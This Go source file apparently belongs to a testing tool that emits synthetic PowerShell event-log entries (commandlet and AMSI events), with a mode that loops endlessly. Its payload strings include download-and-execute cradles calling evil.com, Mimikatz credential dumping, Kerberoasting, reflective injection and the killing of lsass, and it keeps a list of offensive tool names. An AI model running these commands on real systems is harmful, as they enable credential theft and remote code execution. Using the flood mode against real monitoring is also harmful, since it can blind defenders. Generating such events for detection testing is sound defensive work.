package cmd

import (
	"fmt"
	"log"
	"math/rand"
	"syscall"
	"unsafe"
)

var PowerShellProviderGuid = GUID{0xa0c1853b, 0x5c40, 0x4b15, [8]byte{0x87, 0x66, 0x3c, 0xf1, 0xc5, 0x8f, 0x98, 0x5a}}

// PowerShell commandlets to use (avoiding the excluded ones from the user requirements)
var suspiciousPowerShellCommandlets = []string{
	"Invoke-Expression",
	"Invoke-Command",
	"Start-Process",
	"Get-Process",
	"Stop-Process",
	"Get-Service",
	"Set-ExecutionPolicy",
	"Invoke-WebRequest",
	"Invoke-RestMethod",
	"Get-WmiObject",
	"Get-CimInstance",
	"New-PSSession",
	"Enter-PSSession",
	"Remove-Item",
	"Copy-Item",
	"Move-Item",
	"Get-Location",
	"Set-Location",
	"Get-History",
	"Clear-History",
	"Get-EventLog",
	"Get-ADUser",
	"Get-ADComputer",
	"Get-ADGroup",
	"Invoke-Mimikatz",
	"PowerView",
	"BloodHound",
	"Empire",
	"Cobalt-Strike",
	"Metasploit",
	"Get-DomainUser",
	"Get-DomainController",
	"Get-NetSession",
	"Get-NetLoggedon",
	"Find-LocalAdminAccess",
	"Invoke-ShareFinder",
	"Invoke-FileFinder",
	"Get-GPPPassword",
	"Invoke-Kerberoast",
	"Invoke-ASREPRoast",
	"Get-DomainTrust",
	"Get-Forest",
	"Invoke-BloodHound",
	"SharpHound",
	"Rubeus",
	"Certify",
	"Whisker",
	"Invoke-Inveigh",
	"Invoke-PowerShellTcp",
	"Invoke-PowerShellUdp",
	"Invoke-ReversePowerShell",
	"Invoke-BindShell",
	"Invoke-WmiCommand",
	"Invoke-PSExec",
	"Invoke-Shellcode",
	"Invoke-DllInjection",
	"Invoke-ReflectivePEInjection",
	"Invoke-TokenManipulation",
	"Get-System",
	"Invoke-BypassUAC",
	"Invoke-AllChecks",
	"PowerUp",
	"PrivescCheck",
	"JAWS",
	"WinPEAS",
	"Sherlock",
	"PowerSploit",
	"Nishang",
	"PowerTools",
	"Invoke-Obfuscation",
	"Invoke-CradleCrafter",
	"Invoke-DOSfuscation",
}

// AMSI Actions for event 16385
var amsiActions = []string{
	"AMSI_SCANCONTEXT_INITIALIZE",
	"AMSI_SCANCONTEXT_UNINITIALIZE",
	"AMSI_SCAN_BUFFER",
	"AMSI_SCAN_STRING",
	"AMSI_SCAN_FILE",
	"AMSI_RESULT_CLEAN",
	"AMSI_RESULT_NOT_DETECTED",
	"AMSI_RESULT_BLOCKED_BY_ADMIN_START",
	"AMSI_RESULT_BLOCKED_BY_ADMIN_END",
	"AMSI_RESULT_DETECTED",
}

// AMSI Context strings for event 16385
var amsiContexts = []string{
	"PowerShell Script Block",
	"PowerShell Expression",
	"PowerShell Command",
	"WMI Provider Host",
	"JavaScript Engine",
	"VBScript Engine",
	"JScript Engine",
	"Office VBA",
	"Excel Macro",
	"Word Macro",
	"PowerPoint Macro",
	"Windows Script Host",
	"CScript.exe",
	"WScript.exe",
	"PowerShell ISE",
	"PowerShell Console",
	"PowerShell Workflow",
	"PowerShell DSC",
	"PowerShell Remoting",
	"Exchange Management Shell",
}

func randomPowerShellCommandlet() string {
	return suspiciousPowerShellCommandlets[rand.Intn(len(suspiciousPowerShellCommandlets))]
}

func randomAmsiAction() string {
	return amsiActions[rand.Intn(len(amsiActions))]
}

func randomAmsiContext() string {
	return amsiContexts[rand.Intn(len(amsiContexts))]
}

func randomPowerShellPayload() string {
	commandlets := []string{
		"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload')",
		"Get-Process | Where-Object {$_.ProcessName -eq 'lsass'} | Stop-Process -Force",
		"Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'",
		"Get-ADUser -Filter * -Properties * | Export-Csv users.csv",
		"Invoke-Kerberoast | Export-Csv kerberoast.csv",
		"Get-DomainController | Select Name,IPAddress,OperatingSystem",
		"Find-LocalAdminAccess | Out-File admins.txt",
		"Invoke-ShareFinder -CheckShareAccess | Out-File shares.txt",
		"Get-NetSession -ComputerName DC01 | Select UserName,CName,Time",
		"Invoke-BloodHound -CollectionMethod All -Domain evil.corp",
		"Get-GPPPassword | Format-Table -AutoSize",
		"Invoke-ASREPRoast -Domain evil.corp | Export-Csv asrep.csv",
		"powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://evil.com/a'))\"",
		"powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File evil.ps1",
		"Add-Type -TypeDefinition $code; [Win32]::MessageBox(0,'Pwned','Hacked',0)",
		"$bytes = [System.Convert]::FromBase64String($payload); [System.Reflection.Assembly]::Load($bytes)",
		"Invoke-ReflectivePEInjection -PEBytes $PEBytes -ProcName explorer",
		"Get-WmiObject -Class Win32_Process | Where-Object {$_.Name -eq 'powershell.exe'}",
		"Invoke-WmiCommand -ComputerName target -ScriptBlock {Get-Process}",
		"New-PSSession -ComputerName target -Credential $cred | Enter-PSSession",
	}
	return commandlets[rand.Intn(len(commandlets))]
}

func randomContextInfo() string {
	contexts := []string{
		"Script Block ID: " + fmt.Sprintf("%08x-%04x-%04x-%04x-%012x", rand.Uint32(), rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint64()&0xFFFFFFFFFFFF),
		"Engine Version: 5.1.19041.1682",
		"Host Name: ConsoleHost",
		"Host Version: 5.1.19041.1682",
		"Host ID: " + fmt.Sprintf("%08x-%04x-%04x-%04x-%012x", rand.Uint32(), rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint64()&0xFFFFFFFFFFFF),
		"Runspace ID: " + fmt.Sprintf("%08x-%04x-%04x-%04x-%012x", rand.Uint32(), rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint32()&0xFFFF, rand.Uint64()&0xFFFFFFFFFFFF),
		"Pipeline ID: " + fmt.Sprintf("%d", rand.Intn(1000)+1),
		"Command Name: " + randomPowerShellCommandlet(),
		"Command Type: Cmdlet",
		"Script Name: C:\\Users\\user\\Documents\\evil.ps1",
		"Command Path: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
	}
	return contexts[rand.Intn(len(contexts))]
}

func randomUserData() string {
	userData := []string{
		"User: DOMAIN\\admin",
		"User: NT AUTHORITY\\SYSTEM",
		"User: BUILTIN\\Administrators",
		"User: DOMAIN\\serviceaccount",
		"User: WORKGROUP\\user",
		"Session: " + fmt.Sprintf("%d", rand.Intn(10)+1),
		"Process ID: " + fmt.Sprintf("%d", rand.Intn(10000)+1000),
		"Thread ID: " + fmt.Sprintf("%d", rand.Intn(10000)+1000),
		"Authentication: NTLM",
		"Authentication: Kerberos",
		"Elevation: Administrator",
		"Elevation: Standard User",
		"Logon Type: Interactive",
		"Logon Type: Network",
		"Logon Type: RemoteInteractive",
	}
	return userData[rand.Intn(len(userData))]
}

// WriteRandomPowerShellEvent generates spam PowerShell events
func WriteRandomPowerShellEvent() {
	log.Println("Emitting PowerShell Commandlet events...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&PowerShellProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register PowerShell provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	for i := 0; i < 50; i++ {
		var activityId GUID
		hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
		if hr != 0 {
			log.Printf("Failed to create GUID: %d", hr)
			return
		}

		procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

		// Randomly choose between event 7937 (Commandlet) and 16385 (AMSI)
		if rand.Intn(2) == 0 {
			// Event 7937 - Commandlet
			contextInfo := randomContextInfo()
			userData := randomUserData()
			payload := randomPowerShellPayload()

			LogPowerShellCommandletEvent(regHandle, contextInfo, userData, payload, i, true)
		} else {
			// Event 16385 - AMSI
			action := randomAmsiAction()
			amsiContext := randomAmsiContext()

			LogPowerShellAmsiEvent(regHandle, action, amsiContext, i, true)
		}
	}

	procEventUnregister.Call(uintptr(regHandle))
}

// WriteInfiniteRandomPowerShellEvent generates infinite PowerShell events for buffer overflow mode
func WriteInfiniteRandomPowerShellEvent() {
	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&PowerShellProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register PowerShell provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}
	defer procEventUnregister.Call(uintptr(regHandle))

	count := 0
	for {
		if IsEscapePressed() {
			break
		}

		activityId := GetNextGuid()
		procEventActivityId.Call(3, uintptr(unsafe.Pointer(activityId)))

		// Randomly choose between event types
		var success bool
		var providerName string
		if rand.Intn(2) == 0 {
			// Event 7937 - Commandlet
			contextInfo := randomContextInfo()
			userData := randomUserData()
			payload := randomPowerShellPayload()

			success = LogPowerShellCommandletEventQuiet(regHandle, contextInfo, userData, payload, count)
			providerName = "PowerShell-Commandlet"
		} else {
			// Event 16385 - AMSI
			action := randomAmsiAction()
			amsiContext := randomAmsiContext()

			success = LogPowerShellAmsiEventQuiet(regHandle, action, amsiContext, count)
			providerName = "PowerShell-Amsi"
		}

		UpdateProviderStats(providerName, success)
		count++
	}
}

// WritePowerShellEvent generates a single PowerShell event
func WritePowerShellEvent() {
	fmt.Println("Emitting PowerShell Commandlet events...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&PowerShellProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register PowerShell provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	var activityId GUID
	hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
	if hr != 0 {
		log.Printf("Failed to create GUID: %d", hr)
		return
	}

	procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

	// Generate a single event 7937 (Commandlet)
	contextInfo := "Script Block ID: 12345678-1234-5678-9012-123456789012"
	userData := "User: DOMAIN\\admin"
	payload := "Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'"

	LogPowerShellCommandletEvent(regHandle, contextInfo, userData, payload, 0, true)

	procEventUnregister.Call(uintptr(regHandle))
}

// LogPowerShellCommandletEvent logs event ID 7937 (Commandlet)
func LogPowerShellCommandletEvent(regHandle syscall.Handle, contextInfo, userData, payload string, iteration int, verbose bool) {
	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 7937
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16
	eventDescriptor.Level = 4
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000

	eventData := []EventDataDescriptor{
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(contextInfo)))), Size: uint32((len(contextInfo) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(userData)))), Size: uint32((len(userData) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(payload)))), Size: uint32((len(payload) + 1) * 2)},
	}

	if verbose {
		log.Printf("ContextInfo: %s", contextInfo)
		log.Printf("UserData: %s", userData)
		log.Printf("Payload: %s", payload)
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	if status != 0 {
		log.Printf("Failed to write PowerShell Commandlet event: %s", GetWindowsErrorDescription(uint32(status)))
		return
	} else {
		log.Printf("PowerShell Commandlet Event %d written successfully.", iteration)
	}
}

// LogPowerShellCommandletEventQuiet is a quiet version for TUI mode
func LogPowerShellCommandletEventQuiet(regHandle syscall.Handle, contextInfo, userData, payload string, iteration int) bool {
	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 7937
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16
	eventDescriptor.Level = 4
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000

	eventData := []EventDataDescriptor{
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(contextInfo)))), Size: uint32((len(contextInfo) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(userData)))), Size: uint32((len(userData) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(payload)))), Size: uint32((len(payload) + 1) * 2)},
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	return status == 0
}

// LogPowerShellAmsiEvent logs event ID 16385 (AMSI)
func LogPowerShellAmsiEvent(regHandle syscall.Handle, action, amsiContext string, iteration int, verbose bool) {
	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 16385
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16
	eventDescriptor.Level = 4
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000

	eventData := []EventDataDescriptor{
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(action)))), Size: uint32((len(action) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(amsiContext)))), Size: uint32((len(amsiContext) + 1) * 2)},
	}

	if verbose {
		log.Printf("Action: %s", action)
		log.Printf("AmsiContext: %s", amsiContext)
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	if status != 0 {
		log.Printf("Failed to write PowerShell AMSI event: %s", GetWindowsErrorDescription(uint32(status)))
		return
	} else {
		log.Printf("PowerShell AMSI Event %d written successfully.", iteration)
	}
}

// LogPowerShellAmsiEventQuiet is a quiet version for TUI mode
func LogPowerShellAmsiEventQuiet(regHandle syscall.Handle, action, amsiContext string, iteration int) bool {
	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 16385
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16
	eventDescriptor.Level = 4
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000

	eventData := []EventDataDescriptor{
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(action)))), Size: uint32((len(action) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(amsiContext)))), Size: uint32((len(amsiContext) + 1) * 2)},
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	return status == 0
}

// WriteRandomSinglePowerShellEvent generates a single random PowerShell commandlet event (Event 7937)
func WriteRandomSinglePowerShellEvent() {
	fmt.Println("Emitting single random PowerShell Commandlet event...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&PowerShellProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register PowerShell provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	var activityId GUID
	hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
	if hr != 0 {
		log.Printf("Failed to create GUID: %d", hr)
		return
	}

	procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

	// Generate a single random event 7937 (Commandlet)
	contextInfo := randomContextInfo()
	userData := randomUserData()
	payload := randomPowerShellPayload()

	LogPowerShellCommandletEvent(regHandle, contextInfo, userData, payload, 0, true)

	procEventUnregister.Call(uintptr(regHandle))
}

// WriteRandomSinglePowerShellAmsiEvent generates a single random PowerShell AMSI event (Event 16385)
func WriteRandomSinglePowerShellAmsiEvent() {
	fmt.Println("Emitting single random PowerShell AMSI event...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&PowerShellProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register PowerShell provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	var activityId GUID
	hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
	if hr != 0 {
		log.Printf("Failed to create GUID: %d", hr)
		return
	}

	procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

	// Generate a single random event 16385 (AMSI)
	action := randomAmsiAction()
	amsiContext := randomAmsiContext()

	LogPowerShellAmsiEvent(regHandle, action, amsiContext, 0, true)

	procEventUnregister.Call(uintptr(regHandle))
}
